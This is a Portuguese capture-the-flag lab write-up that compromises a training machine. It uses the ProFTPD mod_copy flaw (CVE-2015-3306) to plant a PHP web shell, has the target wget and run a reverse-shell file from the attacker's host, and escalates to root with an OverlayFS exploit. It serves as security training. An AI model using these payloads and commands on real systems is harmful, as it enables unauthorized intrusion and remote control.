# Maq120 - Transferência de Arquivo FTP — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Médio
- **Alvo:** `192.168.10.120`
- **Data:** 09/02/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Comecei verificando as portas abertas com o `nmap`:

```bash
nmap -sSV 192.168.10.120
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-02-09 08:32 -0300
Nmap scan report for 192.168.10.120
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     ProFTPD 1.3.5rc3
22/tcp   open  ssh     OpenSSH 6.6.1p1 Ubuntu 2ubuntu2 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.7 ((Ubuntu))
3306/tcp open  mysql   MySQL 5.5.43-0ubuntu0.14.04.1
Service Info: OS: Linux
```

## 2. Exploração (`ProFTPD 1.3.5 mod_copy` — CVE-2015-3306)

O módulo `mod_copy` do **ProFTPD 1.3.5** permite que usuários não autenticados utilizem os comandos `SITE CPFR` e `SITE CPTO` para copiar arquivos no sistema.

Utilizei o exploit do repositório `t0kx/exploit-CVE-2015-3306` *(dica do Heder)*:

<details>
<summary>Resumo do funcionamento do exploit</summary>

1. Conecta ao FTP sem autenticação e envia `SITE CPFR /proc/self/cmdline`.
2. Define um destino (`SITE CPTO`) contendo código PHP (`<?php echo passthru($_GET['cmd']); ?>`).
3. Copia o arquivo criado para a raiz web (`/var/www/html/backdoor.php`).
4. A requisição HTTP aciona o PHP e permite execução remota de comandos como `www-data`.

</details>

```bash
python3 exploit.py --host 192.168.10.120 --port 21 --path="/var/www/html/"
```

```text
[+] CVE-2015-3306 exploit by t0kx
[+] Exploiting 192.168.10.120:21
[+] Target exploited, accessing shell at http://192.168.10.120/backdoor.php
[+] Running whoami: www-data
```

Verifiquei o `netcat` disponível no alvo:

```bash
curl "http://192.168.10.120/backdoor.php?cmd=whereis%20nc"
# /bin/nc /bin/nc.openbsd
```

Como a versão OpenBSD do `nc` bloqueia a flag `-e`, subi um servidor HTTP local (`python3 -m http.server 8000`), baixei meu arquivo `revshell-gerrard.php` no alvo com `wget` e o executei enquanto escutava na porta `4455`:

```bash
curl -G "http://192.168.10.120/backdoor.php" --data-urlencode "cmd=wget http://192.168.100.2/revshell-gerrard.php"
curl -G "http://192.168.10.120/revshell-gerrard.php"
```

## 3. Escalação de Privilégios (OverlayFS)

Verifiquei a versão do sistema com `uname -a` e `cat /etc/issue`:
- **Kernel:** `3.13.0-24-generic` (`i686`)
- **SO:** Ubuntu `14.04`

Pesquisando com `searchsploit`, encontrei o exploit de escalação de privilégios via **OverlayFS**, que permitia criar um binário SUID durante a operação de *copy-up* entre camadas. Transferi o código em C via `wget`, compilei no alvo, executei e obtive acesso `root`.

## 4. Captura da Flag

- **Flag:** `<FLAG_REDACTED>`
